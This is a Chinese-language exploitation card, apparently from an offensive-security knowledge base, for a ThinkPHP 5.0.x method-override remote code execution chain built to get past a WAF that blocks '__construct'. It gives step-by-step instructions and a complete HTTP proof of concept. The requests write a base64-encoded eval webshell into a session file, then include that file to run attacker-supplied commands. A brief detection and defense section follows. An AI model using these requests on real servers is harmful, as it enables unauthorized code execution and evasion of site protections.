---
id: web-php-framework-thinkphp-5x-method-filter-chain-session-include
title: TP5 method RCE 无 __construct 改造链：_method=filter 注册过滤链，error_reporting 过渡出 phpinfo，Session::set 写会话后 Cookie::get/__include_file 包含执行
type: scenario
domain: web
path: web/php/framework
technique: thinkphp-method-filter-chain-session-include-rce
aliases:
- TP5 RCE 利用链改造
- _method=filter
- __construct 被禁用绕过
- ThinkPHP filter 链写 session 包含
- think\__include_file
tags:
- php
- thinkphp
- rce
- method-override
- filter-chain
- session
- file-inclusion
- waf-bypass
cve: []
severity: critical
confidence: high
status: verified
created: '2026-11-15'
updated: '2026-11-15'
affected_versions: ThinkPHP 5.0.21 ~ 5.0.23（原文实测 5.0.22 + PHP 7.3.4；其他 5.0 版本需调整包含 session 的 payload）
verification:
  verified_by: verifier-V831
  verified_at: '2026-11-15T21:07:41+08:00'
  notes: '已对照原文全文与10张图核对：图01 Request::method 的 $this->{$this->method}($_POST) 无校验、图02 filterValue 首参 POST=server[REQUEST_METHOD] 及 array_pop/call_user_func 链、图03 phpinfo(0) 无输出、图04/05 error_reporting(''test'') 返回 32759、图06 phpinfo 链、图07 POST a=base64 写会话 Set-Cookie 与会话文件内容、图08 Cookie: POST=会话路径+__include_file 执行 phpinfo、图09/10 调试关闭半链，均与卡片一致；已修正步骤3请求方法笔误（原文图07为 POST /index.php?a=...，原卡误写 GET）。版本区间按原文保留 5.0.21~5.0.23（实测 5.0.22 + PHP 7.3.4，其他 5.0 需调整 session 包含 payload）。未验证点：未本地复跑（原文 Windows phpstudy 环境）；error_reporting/PHP 版本相关行为依赖 PHP 7.x 弱类型。调试关闭半链已在 skipped 说明，未纳入。与 invokefunction/__construct 卡为同一 method RCE 的不同链，并列成立。'
---

## 一句话结论

ThinkPHP 5.0.21~5.0.23 的 method RCE 在 `__construct` 关键字被 WAF 拦截时，可用 `_method=filter` 让 `Request::method()` 调用 `Request::filter($_POST)`，把 POST 数组注册成过滤器链；利用过滤器对请求参数值按序 `call_user_func` 的特性，先让 `error_reporting` 把固定首参字符串 `POST` 转成非零整数喂给 `phpinfo`，再用 `base64_decode` + `think\Session::set` 把 PHP 代码写进会话文件，最后用 `\think\Cookie::get('POST')` 把固定首参换成 Cookie 中的会话文件路径、由 `think\__include_file` 包含执行，从而在不用 `__construct` 的情况下完成 RCE。

## 原理

- **可控方法名**：`Request::method()` 在收到 `$_POST[Config::get('var_method')]`（默认 `_method`）时执行 `$this->method = strtoupper($_POST['_method']); $this->{$this->method}($_POST);`，方法名与方法调用参数都不做白名单校验。`_method=filter` 等价于调用 `Request::filter($_POST)`，把整份 POST 数组设为 `$this->filter`；原标准链用的是 `_method=__construct` 覆写属性，这里换成了合法存在的 `filter` 方法，因此不出现 `__construct` 关键字。
- **过滤器如何变成命令链**：读取请求参数时，TP5 对每个值调用 `filterValue($value, $key, $filters)`：`array_pop` 取走过滤器数组最后一项作默认值，剩余元素按顺序执行 `call_user_func($filter, $value)`，上一环返回值作为下一环输入。因此形如 `0=函数名&1=函数名&2=函数名` 的 POST 参数会被当作过滤器数组，链式作用于请求参数值。
- **固定首参的困境**：filterValue 处理的第一个值是 `server[REQUEST_METHOD]`，即字符串 `POST`；`Request::filter()` 生成的过滤器链无法像 `__construct` 那样覆写参数与属性，只能对这个固定值连续做函数变换。要把不可控的 `POST` 引导到可控数据，需要借助框架中「把固定值替换成可控值」的方法。
- **phpinfo 的整数参数**：`phpinfo(0)` 不输出任何信息，而 `phpinfo('POST')` 在 PHP 内部函数参数转换时按 0 处理也不输出；`error_reporting('POST')` 会把参数转成数字并返回旧的错误报告级别（非零整数，原文实测 32759），把该整数传给 `phpinfo` 即可输出。于是链 `POST → error_reporting → phpinfo` 成立。
- **会话写入**：`base64_decode` 把攻击者可控的 `a` 参数解码成 PHP 代码，`think\Session::set` 把该值写入会话存储；`error_reporting` 作为链尾返回整数结束该值处理。原文在 PHP 7.3.4 下得到 `sess_*` 文件内容含 `<?php @eval(base64_decode($_POST['c'])); ?>`，payload 不直接落盘为 webshell，降低静态查杀命中。
- **包含会话文件**：因为过滤器链优先作用于第一个参数 `POST`，直接 `think\__include_file` 会包含不存在的文件并致命报错，导致后续参数不再处理；`\think\Cookie::get` 接收字符串 `POST` 后返回名为 `POST` 的 Cookie 值，把固定首参替换为攻击者可控的会话文件路径，随后 `__include_file` 包含该会话文件；请求中同时携带 `c=<base64 命令>`，会话文件里的 `eval(base64_decode($_POST['c']))` 解码执行。
- **调试关闭时**：原文仅观察到当框架内部发生 Error 时 `error_handler` 会对收集的参数触发同一 filter 链（故意在 route.php 写错可让 phpinfo payload 在 `APP_DEBUG=false` 下执行），但作者未找到完整利用链，属半条链，不纳入本卡主线。

## 触发条件

- ThinkPHP 5.0.21 ~ 5.0.23（原文以 5.0.22 完整版、PHP 7.3.4 实测），可未授权访问任意入口。
- `APP_DEBUG` 开启（调试模式），请求处理会读取 `server[REQUEST_METHOD]` 并走 `filterValue`。
- WAF/防护拦截了 `__construct`、`system` 等标准 payload 关键字，但未拦截 `_method=filter`、`think\Session::set`、`think\__include_file` 等组合。
- 会话目录路径可预测或可读取（如 Windows phpstudy 的 `C:/phpstudy_pro/Extensions/tmp/tmp/sess_<id>`），且包含操作未被 open_basedir 限制。

## 利用步骤

1. 通过报错页/指纹确认 ThinkPHP 5.0.23 等版本，并确认标准 `_method=__construct` payload 被 WAF 拦截。
2. 用 phpinfo 验证过滤器链可控：`POST` body `0=error_reporting&1=phpinfo&_method=filter`，响应输出 phpinfo 页面。
3. 写会话：`POST /index.php?a=<base64(<?php @eval(base64_decode($_POST['c'])); ?>)>`（`a` 在 URL 查询串中，与原文图 07 请求行一致），POST body `0=base64_decode&1=think\Session::set&2=error_reporting&_method=filter`；响应 `Set-Cookie: PHPSESSID=<id>`，服务器会话文件写入解码后的 PHP 代码。
4. 取得会话文件绝对路径（默认 session 保存路径 + `sess_<id>`）。
5. 包含执行：POST body `0=\think\Cookie::get&1=think\__include_file&2=error_reporting&_method=filter&c=<base64(命令)>`，请求头 `Cookie: POST=<会话文件绝对路径>`；`c` 用 base64 编码命令，包含后 eval 执行并回显。
6. 5.0 其他版本：按原文改包含 payload，把会话文件路径放到 `a` 参数、`1=think\__include_file&2=error_reporting&_method=filter`，并保持 `c` 为 base64 命令。

## PoC

```text
# 1) phpinfo 验证
POST /index.php HTTP/1.1
Content-Type: application/x-www-form-urlencoded

0=error_reporting&1=phpinfo&_method=filter

# 2) 写入会话（a 为 base64 后的 PHP 代码，示例解码为 <?php @eval(base64_decode($_POST['c'])); ?>）
POST /index.php?a=PD9waHAgQGV2YWwoYmFzZTY0X2RlY29kZSgkX1BPU1RbJ2MnXSkpOyA/Pg==
Content-Type: application/x-www-form-urlencoded

0=base64_decode&1=think\Session::set&2=error_reporting&_method=filter

# 3) 包含会话并执行命令（c 为 base64 命令）
POST /index.php HTTP/1.1
Cookie: POST=C:/phpstudy_pro/Extensions/tmp/tmp/sess_v6mip0bjhb29prtsiv69f12j93
Content-Type: application/x-www-form-urlencoded

0=\think\Cookie::get&1=think\__include_file&2=error_reporting&_method=filter&c=cGhwaW5mbygpOw==
```

```text
过滤器链（原文）：
POST -> error_reporting -> phpinfo -> 输出信息
输入数据 -> base64_decode -> think\Session::set -> 写入 session
POST -> \think\Cookie::get -> think\__include_file -> 包含会话文件
```

## 变体与关联

- 关联：[[web-php-framework-thinkphp-5x-invokefunction-captcha-rce]] 是同一 method RCE 漏洞的标准 `_method=__construct&filter[]=system` 链；本卡是 `__construct` 被禁用后的改造链，触发方式与 PoC 完全不同。
- 关联：[[web-php-framework-thinkphp-waf-request-keyword-base64-webshell]]（WAF 关键词剥离时改用 base64 管道落盘）、[[web-php-framework-thinkphp-invokefunction-file-put-contents-webshell]]（invokefunction 写文件）。
- 变体：`error_reporting` 的作用只是把字符串参数转成非零整数；任何接受字符串并返回非零整数的函数都可充当 `phpinfo` 前的过渡，但需考虑其在过滤器链中的副作用。
- 变体：会话文件包含也可换成日志包含等其它「固定值→可控路径」的替换器，核心是把 filter 链无法覆写的固定首参改造成可控文件名。
- 边界：调试关闭时仅观察到 Error 触发 filter 链执行 phpinfo，原文未打通完整包含链；若 WAF 拦截 `_method=filter`/`think\Session::set`/`__include_file` 组合、session 路径不可得或 open_basedir 限制包含，则链失效。

## 检测与防御

- 检测：POST 中出现 `_method=filter` 且同时带数字键参数（0/1/2 为函数名）、`think\Session::set`、`think\__include_file`、`\think\Cookie::get`；会话文件内容出现 `<?php eval` 等代码；包含 session 目录路径的请求与异常 phpinfo 输出。
- 防御：升级 ThinkPHP；对 `Request::method()` 的方法名做白名单并禁用 `filter`/`__construct` 等危险方法；WAF 拦截数字键函数名组合与上述类名关键字；生产环境关闭 `APP_DEBUG`；会话文件目录与包含操作加 open_basedir/路径白名单限制。
